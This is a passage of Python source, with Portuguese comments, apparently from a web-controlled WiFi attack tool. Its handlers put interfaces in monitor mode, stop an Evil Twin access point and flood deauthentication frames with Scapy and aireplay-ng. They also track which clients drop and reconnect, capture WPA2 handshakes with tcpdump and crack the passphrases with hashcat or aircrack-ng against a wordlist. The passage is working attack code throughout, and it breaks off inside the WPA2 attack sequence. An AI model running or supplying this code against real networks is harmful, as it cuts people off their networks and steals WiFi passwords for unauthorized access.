                self.app.log.info(f"Modo MONITOR ativado: {monitor_iface}", extra=L("ATAQUE"))
                self._json({
                    "ok": True,
                    "mensagem": f"✅ Modo MONITOR ativado! Interface: {monitor_iface}"
                })
            else:
                return self._erro(500, "Nenhuma interface WiFi encontrada")
        except Exception as e:
            return self._erro(500, f"Erro ao ativar MONITOR: {str(e)}")

    def _post_desativar_monitor(self, d, tok):
        """Desativa modo MONITOR e volta para NORMAL"""
        try:
            monitor_iface = str(d.get("interface") or "wlan0mon").strip()
            self._desativar_monitor_mode(monitor_iface)
            self.app.log.info(f"Modo MONITOR desativado: {monitor_iface}", extra=L("ATAQUE"))
            self._json({
                "ok": True,
                "mensagem": "✅ Volta ao modo NORMAL!"
            })
        except Exception as e:
            return self._erro(500, f"Erro ao desativar MONITOR: {str(e)}")

    def _post_parar_evil_twin(self, d, tok):
        """Para o Evil Twin (Access Point) em execução"""
        try:
            subprocess.run(["sudo", "pkill", "-f", "hostapd"], timeout=5, capture_output=True)
            self.app.log.info("Evil Twin parado", extra=L("ATAQUE"))
            # 🛡️ PROTEÇÃO MÚTUA: Resetar estado
            with self.app.lock_operacao:
                if self.app.operacao_ativa == "evil_twin":
                    self.app.operacao_ativa = None
            self._json({
                "ok": True,
                "mensagem": "✅ Evil Twin parado com sucesso!"
            })
        except subprocess.TimeoutExpired:
            with self.app.lock_operacao:
                if self.app.operacao_ativa == "evil_twin":
                    self.app.operacao_ativa = None
            return self._erro(500, "Timeout ao parar AP")
        except Exception as e:
            with self.app.lock_operacao:
                if self.app.operacao_ativa == "evil_twin":
                    self.app.operacao_ativa = None
            return self._erro(500, f"Erro ao parar Evil Twin: {str(e)}")

    def _post_enviar_disassoc(self, d, tok):
        """Envia pacote de desassociação para desconectar cliente da rede"""
        bssid = str(d.get("bssid") or "").strip().upper()
        mac = str(d.get("mac") or "").strip().upper()
        canal = str(d.get("canal") or "6").strip()  # Canal padrão: 6
        iface_monitor = str(d.get("iface_monitor") or "").strip() or self._detectar_monitor_iface()

        if not bssid:
            return self._erro(400, "BSSID é obrigatório")

        if not re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", bssid):
            return self._erro(400, f"BSSID inválido: {bssid}")

        if mac and not re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", mac):
            return self._erro(400, f"MAC inválido: {mac}")

        try:
            # 🔥 TENTAR COM SCAPY PRIMEIRO (funciona com WPA2 sem auth)
            self.app.log.debug(f"Tentando desassoc scapy: {bssid} -> {mac} canal {canal}", extra=L("ATAQUE"))
            if self._injetar_com_scapy(bssid, iface_monitor, canal, "deauth"):
                self._json({"ok": True, "mensagem": f"✅ Desassociação com Scapy bem-sucedida (50 pacotes deauth)"})
                return

            # Fallback: aireplay-ng
            # 🔥 TENTAR COM AIREPLAY-NG (se Scapy não funcionar)
            self.app.log.debug(f"Fallback aireplay-ng: {bssid} -> {mac} canal {canal}", extra=L("ATAQUE"))
            if not shutil.which("aireplay-ng"):
                return self._erro(500, "aireplay-ng não instalado (apt install aircrack-ng)")

            if not mac:
                mac = "FF:FF:FF:FF:FF:FF"

            if not iface_monitor:
                return self._erro(500, "Nenhuma interface monitor disponível")

            # 🔥 MODO HIGH - Desassoc agressiva (100 pacotes)
            if canal == "hop":
                # 🔄 CHANNEL HOPPING - tentar todos os canais
                import threading
                priv = self.app.cap._prefixo_priv()
                proc = subprocess.Popen(
                    priv + ["aireplay-ng", "--deauth", "0", "-a", bssid, "-c", mac, iface_monitor],
                    stdout=subprocess.PIPE, stderr=subprocess.PIPE
                )

                def hop_channels_deauth():
                    for _ in range(50):
                        for ch in range(1, 14):
                            subprocess.run(["iwconfig", iface_monitor, "channel", str(ch)], capture_output=True, timeout=1)
                            time.sleep(0.2)
                            if proc.poll() is not None:
                                return

                hop_thread = threading.Thread(target=hop_channels_deauth, daemon=True)
                hop_thread.start()

                try:
                    stdout, stderr = proc.communicate(timeout=30)
                    self.app.log.debug(f"aireplay-ng deauth stdout: {stdout[:200]}", extra=L("ATAQUE"))
                    self.app.log.debug(f"aireplay-ng deauth stderr: {stderr[:200]}", extra=L("ATAQUE"))
                    if proc.returncode != 0 and proc.returncode != -15:
                        err_text = stderr.decode()[:200] or stdout.decode()[:200] or f"código {proc.returncode}"
                        if "permission" in err_text.lower() or "operation not permitted" in err_text.lower():
                            hint = "\n\nSOLUÇÃO: Execute: sudo bash CONFIGURAR_PRIVILÉGIOS.sh"
                        else:
                            hint = ""
                        return self._erro(500, f"Erro no deauth: {err_text}{hint}")
                except subprocess.TimeoutExpired:
                    proc.kill()
                    return self._erro(500, "Timeout no deauth (hopping)")
            else:
                # Canal fixo
                subprocess.run(["iwconfig", iface_monitor, "channel", canal], capture_output=True, timeout=5)
                time.sleep(0.5)
                priv = self.app.cap._prefixo_priv()
                cmd = priv + ["aireplay-ng", "--deauth", "100", "-a", bssid, "-c", mac, iface_monitor]
                self.app.log.debug(f"Executando: {' '.join(cmd)}", extra=L("ATAQUE"))
                proc = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
                self.app.log.debug(f"aireplay-ng deauth stdout: {proc.stdout[:200]}", extra=L("ATAQUE"))
                self.app.log.debug(f"aireplay-ng deauth stderr: {proc.stderr[:200]}", extra=L("ATAQUE"))
                if proc.returncode != 0:
                    err_text = proc.stderr or proc.stdout or 'sem detalhes'
                    if "permission" in err_text.lower() or "operation not permitted" in err_text.lower():
                        hint = "\n\nSOLUÇÃO: Execute: sudo bash CONFIGURAR_PRIVILÉGIOS.sh"
                    else:
                        hint = ""
                    return self._erro(500, f"Erro ao enviar deauth ({proc.returncode}): {err_text}{hint}")

            self.app.log.info(f"Disassoc REAL: {bssid} -> {mac}, canal={canal}", extra=L("ATAQUE"))
            self._json({"ok": True, "mensagem": f"✅ Desassociação enviada para {mac} no AP {bssid} (100 pacotes deauth)"})

        except subprocess.TimeoutExpired:
            return self._erro(500, "Timeout no deauth")
        except Exception as e:
            return self._erro(500, f"Erro na desassociação: {str(e)}")

    def _listar_clientes_conectados(self, bssid):
        """Lista clientes conectados a um AP específico usando iw ou airmon-ng"""
        try:
            clientes = []

            # Tentar com iw (método 1)
            if shutil.which("iw"):
                cmd = ["iw", "station", "dump"]
                try:
                    result = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
                    for linha in result.stdout.split('\n'):
                        if linha.startswith('Station '):
                            mac = linha.split(' ')[1].strip()
                            if mac.count(':') == 5:  # MAC address válido
                                clientes.append(mac)
                except:
                    pass

            # Fallback: usar arp-scan (método 2)
            if not clientes and shutil.which("arp-scan"):
                try:
                    cmd = ["arp-scan", "--localnet", "--quiet"]
                    result = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
                    for linha in result.stdout.split('\n'):
                        if ':' in linha and '\t' in linha:
                            partes = linha.split('\t')
                            if len(partes) >= 2:
                                mac = partes[0].strip()
                                if mac.count(':') == 5:
                                    clientes.append(mac)
                except:
                    pass

            return list(set(clientes))  # Remove duplicatas
        except Exception as e:
            self.app.log.warning(f"Erro listando clientes: {str(e)}", extra=L("ATAQUE"))
            return []

    def _monitorar_deauth_efetivo(self, bssid, iface_monitor, duracao=30, callback=None):
        """Monitora se deauth foi efetivo - detecta desconexões e reconexões em tempo real"""
        try:
            # 1️⃣ CAPTURAR CLIENTES ANTES DO DEAUTH
            clientes_antes = self._listar_clientes_conectados(bssid)

            if callback:
                callback("monitoramento_inicio", {
                    "clientes_antes": clientes_antes,
                    "clientes_count": len(clientes_antes),
                    "bssid": bssid,
                    "timestamp": datetime.now().isoformat()
                })

            # 2️⃣ MONITORAR DURANTE A CAPTURA
            clientes_desconectados = []
            clientes_reconectados = []
            tempo_reconexao = {}
            tempo_inicio_monitor = time.time()

            while (time.time() - tempo_inicio_monitor) < duracao:
                clientes_agora = self._listar_clientes_conectados(bssid)

                # Detectar desconexões (clientes que estavam mas sumiram)
                novos_desconectados = [c for c in clientes_antes if c not in clientes_agora and c not in clientes_desconectados]
                if novos_desconectados:
                    clientes_desconectados.extend(novos_desconectados)
                    if callback:
                        callback("desconexao_detectada", {
                            "clientes_saidos": novos_desconectados,
                            "total_desconectados": len(clientes_desconectados),
                            "timestamp": datetime.now().isoformat(),
                            "tempo_decorrido": int(time.time() - tempo_inicio_monitor)
                        })

                # Detectar reconexões (clientes que voltaram)
                novos_reconectados = [c for c in clientes_agora if c not in clientes_antes and c not in clientes_reconectados]
                if novos_reconectados:
                    clientes_reconectados.extend(novos_reconectados)
                    for mac in novos_reconectados:
                        tempo_reconexao[mac] = int(time.time() - tempo_inicio_monitor)

                    if callback:
                        callback("reconexao_detectada", {
                            "clientes_voltaram": novos_reconectados,
                            "total_reconectados": len(clientes_reconectados),
                            "timestamp": datetime.now().isoformat(),
                            "tempo_reconexao_segundos": tempo_reconexao.get(novos_reconectados[0], 0)
                        })

                time.sleep(1)  # Checar a cada 1 segundo

            # 3️⃣ RESULTADO FINAL
            resultado = {
                "clientes_antes": clientes_antes,
                "clientes_desconectados": clientes_desconectados,
                "clientes_reconectados": clientes_reconectados,
                "tempo_reconexao": tempo_reconexao,
                "deauth_efetivo": len(clientes_desconectados) > 0,
                "handshake_esperado": len(clientes_reconectados) > 0,
                "resumo": f"{'✅' if len(clientes_desconectados) > 0 else '⚠️'} {len(clientes_desconectados)} desconectados, {len(clientes_reconectados)} reconectados"
            }

            if callback:
                callback("monitoramento_completo", resultado)

            return resultado

        except Exception as e:
            self.app.log.error(f"Erro monitoramento deauth: {str(e)}", extra=L("ATAQUE"))
            return {"erro": str(e), "deauth_efetivo": False}

    def _listar_clientes_conectados(self, bssid, iface_monitor, duracao=3):
        """Retorna LISTA de MACs dos clientes conectados ao AP"""
        try:
            cmd = [
                "tshark", "-i", iface_monitor,
                "-Y", f"(wlan.bssid == {bssid})",
                "-T", "fields", "-e", "wlan.sa", "-e", "wlan.da",
                "-c", str(max(1000, duracao * 100)),
                "-a", f"duration:{duracao}"
            ]

            result = subprocess.run(cmd, capture_output=True, text=True, timeout=duracao+5)

            clientes_unicos = set()
            for linha in result.stdout.split('\n'):
                campos = linha.strip().split('\t')
                if len(campos) >= 2:
                    sa, da = campos[0].strip(), campos[1].strip()
                    if sa and sa != bssid and sa != "ff:ff:ff:ff:ff:ff":
                        clientes_unicos.add(sa.lower())
                    if da and da != bssid and da != "ff:ff:ff:ff:ff:ff":
                        clientes_unicos.add(da.lower())

            lista_clientes = sorted(list(clientes_unicos))
            self.app.log.debug(f"[CLIENTES] {bssid}: {len(lista_clientes)} clientes: {lista_clientes}", extra=L("ATAQUE"))
            return lista_clientes

        except Exception as e:
            self.app.log.warning(f"[CLIENTES] Erro listando clientes: {str(e)}", extra=L("ATAQUE"))
            return []

    def _contar_clientes_conectados(self, bssid, iface_monitor, duracao=3):
        """Conta clientes (wrapper para compatibilidade)"""
        return len(self._listar_clientes_conectados(bssid, iface_monitor, duracao))

    def _monitorar_deauth_broadcast(self, bssid, iface_monitor, canal, duracao=30, callback=None):
        """Monitora efeito do deauth via detecção de tráfego (desconexão = queda de tráfego)"""
        try:
            import threading

            # 1️⃣ FASE 1: Medir tráfego ANTES do deauth (baseline)
            self.app.log.debug(f"[DEAUTH INTELIGENTE] Fase 1: medindo baseline de tráfego...", extra=L("ATAQUE"))

            pacotes_antes = self._contar_pacotes_dados(bssid, iface_monitor, duracao=3)
            clientes_antes_lista = self._listar_clientes_conectados(bssid, iface_monitor, duracao=3)
            clientes_antes_count = len(clientes_antes_lista)
            clientes_detectados_por_trafego = pacotes_antes > 10  # Se >10 pacotes, há clientes

            if callback:
                callback("monitoramento_inicio", {
                    "metodo": "deauth_broadcast_inteligente",
                    "baseline_pacotes": pacotes_antes,
                    "clientes_antes_total": clientes_antes_count,
                    "clientes_conectados": clientes_antes_lista,
                    "clientes_suspeitos": "sim" if clientes_detectados_por_trafego else "não detectados",
                    "bssid": bssid,
                    "timestamp": datetime.now().isoformat()
                })

            # 2️⃣ FASE 2: Injetar deauth BROADCAST
            self.app.log.info(f"[DEAUTH] Injetando deauth broadcast no canal {canal}", extra=L("ATAQUE"))
            self._injetar_com_scapy(bssid, iface_monitor, canal, tipo="deauth")

            # 3️⃣ FASE 3: Monitorar queda de tráfego (desconexão)
            desconexao_detectada = False
            tempo_desconexao = None
            tempo_inicio = time.time()
            pacotes_minimos = max(2, pacotes_antes // 10)  # Esperar por 90% de queda
            clientes_desconectados_lista = []

            self.app.log.debug(f"[DEAUTH] Aguardando queda de tráfego (threshold: {pacotes_minimos} pkts)...", extra=L("ATAQUE"))

            for i in range(5):  # Verificar 5 vezes em 5 segundos
                time.sleep(1)
                pacotes_agora = self._contar_pacotes_dados(bssid, iface_monitor, duracao=1)

                if pacotes_agora < pacotes_minimos and pacotes_antes > 10:
                    desconexao_detectada = True
                    tempo_desconexao = time.time() - tempo_inicio

                    # Listar clientes que desconectaram
                    clientes_agora = self._listar_clientes_conectados(bssid, iface_monitor, duracao=1)
                    clientes_desconectados_lista = [mac for mac in clientes_antes_lista if mac not in clientes_agora]

                    self.app.log.info(f"[DEAUTH] ❌ Desconexão detectada em {tempo_desconexao:.1f}s (tráfego caiu de {pacotes_antes} para {pacotes_agora})", extra=L("ATAQUE"))

                    if callback:
                        callback("desconexao_detectada", {
                            "metodo": "queda_trafego",
                            "pacotes_antes": pacotes_antes,
                            "pacotes_depois": pacotes_agora,
                            "clientes_desconectados_total": len(clientes_desconectados_lista),
                            "clientes_desconectados": clientes_desconectados_lista,
                            "tempo_decorrido": int(tempo_desconexao),
                            "timestamp": datetime.now().isoformat()
                        })

                        # Enviar evento de estatísticas
                        callback("monitoramento_estatisticas", {
                            "clientes_conectados": clientes_antes_lista,
                            "clientes_desconectados": clientes_desconectados_lista,
                            "clientes_reconectados": [],
                            "timestamp": datetime.now().isoformat()
                        })
                    break

            # 4️⃣ FASE 4: Monitorar volta de tráfego (reconexão = handshake!)
            reconexao_detectada = False
            tempo_reconexao_secs = 0
            clientes_reconectados_lista = []

            if desconexao_detectada:
                self.app.log.debug(f"[DEAUTH] Aguardando reconexão (volta de tráfego)...", extra=L("ATAQUE"))

                tempo_monitoramento_inicio = time.time()
                while (time.time() - tempo_monitoramento_inicio) < (duracao - int(tempo_desconexao) - 5):
                    time.sleep(1)
                    pacotes_reconexao = self._contar_pacotes_dados(bssid, iface_monitor, duracao=1)

                    if pacotes_reconexao > pacotes_minimos:
                        reconexao_detectada = True
                        tempo_reconexao_secs = int(time.time() - tempo_monitoramento_inicio)

                        # Listar clientes que se reconectaram
                        clientes_reconexao = self._listar_clientes_conectados(bssid, iface_monitor, duracao=1)
                        clientes_reconectados_lista = [mac for mac in clientes_desconectados_lista if mac in clientes_reconexao]

                        self.app.log.info(f"[DEAUTH] ✅ Reconexão detectada em {tempo_reconexao_secs}s (tráfego voltou: {pacotes_reconexao} pkts)", extra=L("ATAQUE"))

                        if callback:
                            callback("reconexao_detectada", {
                                "metodo": "volta_trafego",
                                "pacotes_reconexao": pacotes_reconexao,
                                "clientes_reconectados_total": len(clientes_reconectados_lista),
                                "clientes_reconectados": clientes_reconectados_lista,
                                "tempo_reconexao_segundos": tempo_reconexao_secs,
                                "timestamp": datetime.now().isoformat()
                            })

                            # Enviar evento de estatísticas atualizado
                            callback("monitoramento_estatisticas", {
                                "clientes_conectados": clientes_antes_lista,
                                "clientes_desconectados": clientes_desconectados_lista,
                                "clientes_reconectados": clientes_reconectados_lista,
                                "timestamp": datetime.now().isoformat()
                            })
                        break

            # 5️⃣ RESULTADO FINAL
            resultado = {
                "metodo": "deauth_broadcast_inteligente",
                "baseline_pacotes": pacotes_antes,
                "clientes_antes_total": clientes_antes_count,
                "clientes_antes_lista": clientes_antes_lista,
                "clientes_desconectados_total": len(clientes_desconectados_lista),
                "clientes_desconectados_lista": clientes_desconectados_lista,
                "clientes_reconectados_total": len(clientes_reconectados_lista),
                "clientes_reconectados_lista": clientes_reconectados_lista,
                "desconexao_detectada": desconexao_detectada,
                "reconexao_detectada": reconexao_detectada,
                "tempo_desconexao": int(tempo_desconexao) if tempo_desconexao else 0,
                "tempo_reconexao": tempo_reconexao_secs,
                "deauth_efetivo": desconexao_detectada,
                "handshake_esperado": reconexao_detectada,
                "resumo": f"{'✅' if desconexao_detectada else '⚠️'} Deauth: {desconexao_detectada}, Reconexão: {reconexao_detectada}"
            }

            if callback:
                callback("monitoramento_resultado", resultado)

                # Enviar evento final de estatísticas
                callback("monitoramento_estatisticas", {
                    "clientes_conectados": clientes_antes_lista,
                    "clientes_desconectados": clientes_desconectados_lista,
                    "clientes_reconectados": clientes_reconectados_lista,
                    "timestamp": datetime.now().isoformat()
                })

            return resultado

        except Exception as e:
            self.app.log.error(f"[DEAUTH] Erro monitoramento broadcast: {str(e)}", extra=L("ATAQUE"))
            return {"erro": str(e), "deauth_efetivo": False}

    def _contar_pacotes_dados(self, bssid, iface_monitor, duracao=1):
        """Conta pacotes de DADOS (não beacons/probes) em um intervalo de tempo"""
        try:
            # Filtro tshark: dados TO/FROM o BSSID (exclui beacons/probes)
            cmd = [
                "tshark", "-i", iface_monitor,
                "-Y", f"(wlan.bssid == {bssid}) && (wlan.fc.type_subtype in {{8,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47}})",
                "-c", str(max(1000, duracao * 100)),  # Capturar até 1000 pacotes
                "-a", f"duration:{duracao}"
            ]

            result = subprocess.run(cmd, capture_output=True, text=True, timeout=duracao+5)
            # Contar linhas de saída (cada linha = 1 pacote)
            pacotes = len([l for l in result.stdout.split('\n') if l.strip()])

            self.app.log.debug(f"[TRÁFEGO] {bssid}: {pacotes} pacotes de dados em {duracao}s", extra=L("ATAQUE"))
            return pacotes

        except Exception as e:
            self.app.log.warning(f"[TRÁFEGO] Erro contando pacotes: {str(e)}", extra=L("ATAQUE"))
            return 0

    def _detectar_monitor_iface(self):
        """Detecta interface monitor ou cria uma"""
        try:
            result = subprocess.run(["ip", "link", "show"], capture_output=True, text=True, timeout=5)
            for linha in result.stdout.split('\n'):
                if 'mon' in linha.lower():
                    partes = linha.split(':')
                    if len(partes) >= 2:
                        iface = partes[1].strip()
                        if iface:
                            return iface
            subprocess.run(["airmon-ng", "start", "wlan0"], capture_output=True, timeout=10)
            time.sleep(1)
            return 'wlan0mon'
        except:
            return 'wlan0mon'

    def _injetar_com_scapy(self, bssid, iface_monitor, canal, tipo="deauth"):
        """Injeta pacotes com Scapy (funciona com WPA2 sem autenticação)"""
        try:
            from scapy.all import Dot11, Dot11Deauth, RadioTap, sendp

            # Configurar canal
            subprocess.run(["iwconfig", iface_monitor, "channel", str(canal)], capture_output=True, timeout=5)
            time.sleep(0.5)

            # Criar pacote de deauth
            dot11 = Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)
            deauth = Dot11Deauth(reason=7)  # reason 7 = CLASS3_FRAME_FROM_NONAUTH_STA
            frame = RadioTap()/dot11/deauth

            # Enviar 50 pacotes
            self.app.log.debug(f"Injetando 50 deauth frames com scapy no canal {canal}", extra=L("ATAQUE"))
            sendp(frame, iface=iface_monitor, count=50, verbose=False, inter=0.1)

            return True
        except ImportError:
            return False
        except Exception as e:
            self.app.log.error(f"Erro scapy: {str(e)}", extra=L("ATAQUE"))
            return False

    def _capturar_handshake(self, bssid, iface_monitor, duracao=30):
        """Captura 4-way handshake WPA2 (aguarda reconexão após deauth)"""
        try:
            # 🔒 FIX #3 e #5: Adicionar UUID e proteção de /tmp
            import uuid
            job_id = str(uuid.uuid4())[:8]
            arquivo = f"/tmp/bf_{job_id}_handshake.cap"

            # 🔒 FIX #5: Usar umask para permitir leitura por usuário/grupo
            old_umask = os.umask(0o022)  # Permite 0o644 (rw-r--r--)
            try:
                # tcpdump filtra apenas handshake do AP específico
                cmd = ["tcpdump", "-i", iface_monitor, "-w", arquivo,
                       f"(ether host {bssid}) or (wlan addr1 {bssid} or wlan addr2 {bssid})"]

                self.app.log.debug(f"Capturando handshake por {duracao}s", extra=L("ATAQUE"))
                # 🔒 FIX #6: Adicionar timeout
                try:
                    result = subprocess.run(cmd, timeout=duracao+5, capture_output=True)
                except subprocess.TimeoutExpired:
                    # Normal - esperamos que termine após a duração
                    pass

                # Permitir leitura do arquivo para hashcat
                if os.path.exists(arquivo):
                    os.chmod(arquivo, 0o644)
                    # Mudar proprietário para usuário atual
                    try:
                        os.chown(arquivo, os.getuid(), os.getgid())
                    except (OSError, PermissionError):
                        pass

                return arquivo
            finally:
                os.umask(old_umask)
        except Exception as e:
            self.app.log.error(f"Erro captura: {str(e)}", extra=L("ATAQUE"))
            return None

    def _validar_handshake(self, arquivo_cap):
        """Valida se o arquivo .cap contém um 4-way handshake WPA2 completo"""
        if not os.path.exists(arquivo_cap):
            return {"valido": False, "motivo": "Arquivo não encontrado", "count": 0}

        tamanho_mb = os.path.getsize(arquivo_cap) / (1024 * 1024)

        # Verificar tamanho mínimo (handshake WPA2 tem ~300+ bytes)
        if tamanho_mb < 0.0001:  # Menos de ~100 bytes
            return {"valido": False, "motivo": "Arquivo muito pequeno (< 100 bytes)", "count": 0}

        try:
            # Tentar usar tshark para contar EAPOL frames
            if shutil.which("tshark"):
                cmd = ["tshark", "-r", arquivo_cap, "-Y", "eapol", "-T", "fields"]
                try:
                    result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
                    eapol_count = len([l for l in result.stdout.split('\n') if l.strip()])

                    # Handshake WPA2 precisa de 4 frames EAPOL (ou 2 se apenas retransmissão)
                    valido = eapol_count >= 2
                    motivo = f"✅ Handshake válido ({eapol_count} frames EAPOL)" if valido else f"❌ Incompleto ({eapol_count} frames)"

                    return {"valido": valido, "motivo": motivo, "count": eapol_count}
                except subprocess.TimeoutExpired:
                    return {"valido": False, "motivo": "Timeout na análise", "count": 0}

            # Fallback: apenas verificar tamanho
            # Handshake válido tem geralmente > 1KB
            if tamanho_mb > 0.001:  # > ~1KB
                return {"valido": True, "motivo": "✅ Arquivo válido (baseado em tamanho)", "count": 4}
            else:
                return {"valido": False, "motivo": "❌ Arquivo muito pequeno (< 1KB)", "count": 0}

        except Exception as e:
            self.app.log.warning(f"Erro validação handshake: {str(e)}", extra=L("ATAQUE"))
            return {"valido": False, "motivo": f"Erro: {str(e)[:50]}", "count": 0}

    def _quebrar_senha_wpa2(self, arquivo_cap, bssid, wordlist="/usr/share/wordlists/rockyou.txt"):
        """Quebra senha WPA2 com Hashcat (otimizado via OpenCL) ou aircrack-ng"""
        try:
            if not os.path.exists(wordlist):
                self.app.log.warning(f"Wordlist não encontrada: {wordlist}", extra=L("ATAQUE"))
                return None

            if shutil.which("hashcat"):
                self.app.log.debug(f"Quebra com Hashcat (OpenCL otimizado)...", extra=L("ATAQUE"))
                return self._quebrar_com_hashcat(arquivo_cap, bssid, wordlist)

            if shutil.which("aircrack-ng"):
                self.app.log.debug(f"Hashcat não disponível, usando aircrack-ng", extra=L("ATAQUE"))
                return self._quebrar_com_aircrack(arquivo_cap, bssid, wordlist)

            self.app.log.error("Hashcat e aircrack-ng não disponíveis", extra=L("ATAQUE"))
            return None
        except Exception as e:
            self.app.log.error(f"Erro quebra WPA2: {str(e)}", extra=L("ATAQUE"))
            return None

    def _quebrar_com_hashcat(self, arquivo_cap, bssid, wordlist):
        """Quebra WPA2 com Hashcat modo 22000 (WPA2-PSK)"""
        try:
            # 🔧 FIX: Converter .pcap para formato 22000 se necessário
            arquivo_hash = arquivo_cap
            if arquivo_cap.endswith('.cap'):
                arquivo_hash = arquivo_cap.replace('.cap', '.22000')
                # Tentar converter com hcxpcapngtool se disponível
                if shutil.which("hcxpcapngtool"):
                    # 📊 FEEDBACK: Início da conversão
                    _seq_log("🔄 CONVERSÃO: iniciando .pcap → HCCAPX...")
                    self.app.log.info(f"Convertendo .pcap para formato 22000: {arquivo_cap}", extra=L("ATAQUE"))

                    conv_cmd = ["hcxpcapngtool", "-o", arquivo_hash, arquivo_cap]
                    try:
                        inicio = time.time()
                        proc = subprocess.run(conv_cmd, capture_output=True, text=True, timeout=120, check=False)
                        duracao = time.time() - inicio

                        # 📊 FEEDBACK: Verificar sucesso da conversão
                        if os.path.exists(arquivo_hash) and os.path.getsize(arquivo_hash) > 0:
                            tamanho_mb = os.path.getsize(arquivo_hash) / (1024 * 1024)
                            msg_sucesso = f"🟢 CONVERSÃO OK: {arquivo_hash} ({tamanho_mb:.2f}MB) em {duracao:.1f}s"
                            _seq_log(msg_sucesso)
                            self.app.log.info(msg_sucesso, extra=L("ATAQUE"))
                        else:
                            raise RuntimeError(f"Arquivo .22000 vazio ou não criado")
                    except subprocess.TimeoutExpired:
                        msg_erro = "⏱️ CONVERSÃO: timeout (>120s) - arquivo .pcap muito grande"
                        _seq_log(msg_erro)
                        self.app.log.error(msg_erro, extra=L("ATAQUE"))
                        arquivo_hash = arquivo_cap
                    except Exception as e:
                        msg_erro = f"❌ CONVERSÃO FALHOU: {str(e)[:100]} - usando .cap direto"
                        _seq_log(msg_erro)
                        self.app.log.warning(msg_erro, extra=L("ATAQUE"))
                        arquivo_hash = arquivo_cap

            arquivo_pot = "/tmp/hashcat_output.pot"

            cmd = ["hashcat", "-m", "22000", "-a", "0",
                   "--workload-profile=3",
                   "-w", "4",
                   "-O",
                   "--outfile", arquivo_pot,
                   "--outfile-format=3",
                   wordlist, arquivo_hash]

            self.app.log.debug(f"Hashcat modo 22000: {arquivo_cap}", extra=L("ATAQUE"))
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=1800)

            if proc.returncode in [0, 1]:
                if os.path.exists(arquivo_pot):
                    with open(arquivo_pot, 'r') as f:
                        saida = f.read().strip()
                        if saida:
                            linhas = saida.split('\n')
                            for linha in linhas:
                                if ":" in linha:
                                    partes = linha.split(":")
                                    if len(partes) >= 5:
                                        senha = partes[-1]
                                        return f"✅ SENHA ENCONTRADA: {senha}"

                if proc.returncode == 0:
                    if "recovered" in proc.stdout or "Recovered" in proc.stdout:
                        return f"✅ HASHCAT: Senha encontrada (ver logs)"

                return None

            return None
        except subprocess.TimeoutExpired:
            self.app.log.warning("Timeout Hashcat (30 min)", extra=L("ATAQUE"))
            return None
        except Exception as e:
            self.app.log.error(f"Erro Hashcat: {str(e)}", extra=L("ATAQUE"))
            return None

    def _quebrar_com_aircrack(self, arquivo_cap, bssid, wordlist):
        """Quebra WPA2 com aircrack-ng (CPU, fallback)"""
        try:
            cmd = ["aircrack-ng", "-w", wordlist, "-b", bssid, arquivo_cap]
            self.app.log.debug(f"aircrack-ng: {arquivo_cap}", extra=L("ATAQUE"))

            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=600)  # 10 min

            if "KEY FOUND!" in proc.stdout or "Passphrase" in proc.stdout:
                linhas = proc.stdout.split('\n')
                for linha in linhas:
                    if "KEY FOUND!" in linha:
                        # Extrai a senha
                        match = re.search(r'\((.*?)\)', linha)
                        if match:
                            return f"✅ SENHA ENCONTRADA: {match.group(1)}"
                    elif "Passphrase" in linha:
                        return f"✅ {linha.strip()}"

            return None
        except subprocess.TimeoutExpired:
            self.app.log.warning("Timeout aircrack-ng (10 min)", extra=L("ATAQUE"))
            return None
        except Exception as e:
            self.app.log.error(f"Erro aircrack-ng: {str(e)}", extra=L("ATAQUE"))
            return None

    def _post_executar_sequencia_wpa2(self, d, tok):
        """Executa sequência WPA2 (Deauth → Captura → Crack) ou roteia para Opção A/B"""
        # ✅ Se houver parâmetro opcao, rotear para _post_iniciar_sequencia_wpa2
        if "opcao" in d or d.get("opcao"):
            return self._post_iniciar_sequencia_wpa2(d, tok)

        # Senão, executar sequência GPU padrão (Opção B)
        global _SEQ, _SEQ_TRAVA

        # 🔓 RESET IMEDIATO (antes de qualquer validação) - com dados REAIS, sem verificações
        with _SEQ_TRAVA:
            if _SEQ["ativo"]:
                self.app.log.warning(f"⚠️ Limpando sequência anterior...", extra=L("ATAQUE"))
                _SEQ["ativo"] = False

        bssid = str(d.get("bssid") or "").strip().upper()
        canal = str(d.get("canal") or "1").strip()
        iface_monitor = str(d.get("iface_monitor") or "").strip() or self._detectar_monitor_iface()
        wordlist = str(d.get("wordlist") or "/usr/share/wordlists/rockyou.txt").strip()

        if not bssid:
            return self._erro(400, "BSSID é obrigatório")

        if not re.match(r"^([0-9A-F]{2}:){5}[0-9A-F]{2}$", bssid):
            return self._erro(400, f"BSSID inválido: {bssid}")

        if not os.path.exists(wordlist):
            return self._erro(400, f"Wordlist não encontrada: {wordlist}")

        def executar_sequencia():
            try:
                ssid = str(d.get("ssid") or "").strip() or "DESCONHECIDO"
                _seq_reset(bssid, ssid=ssid, canal=canal)
                threading.Thread(target=_seq_ticker, daemon=True, name="seq-tick").start()
                self.app.log.info(f"=== INICIANDO SEQUÊNCIA WPA2 (GPU) para {bssid} ===", extra=L("ATAQUE"))
                _seq_log(f"=== SEQUÊNCIA WPA2 (GPU) iniciada para {bssid} ===")

                # ETAPA 1: Injeção (Deauth)
                _seq_etapa(1, 5)
                _seq_log("[1/3] INJEÇÃO: enviando deauth frames...")
                self.app.log.info(f"[1/3] INJEÇÃO: Enviando deauth frames...", extra=L("ATAQUE"))
                if not self._injetar_com_scapy(bssid, iface_monitor, canal, "deauth"):
                    self.app.log.error(f"Falha na injeção", extra=L("ATAQUE"))
                    _seq_log("🔴 ERRO: falha na injeção de deauth")
                    _seq_set(status="erro", resultado="Falha na injeção de deauth")
                    return
                _seq_set(progresso=100)
                _seq_log("🟢 Deauth enviado (50 pacotes)")
                time.sleep(2)

                # ETAPA 2: Captura de Handshake
                _seq_etapa(2, 32)
                _seq_log("[2/3] CAPTURA: aguardando 4-way handshake (30s)...")
                self.app.log.info(f"[2/3] CAPTURA: Aguardando 4-way handshake (30s)...", extra=L("ATAQUE"))
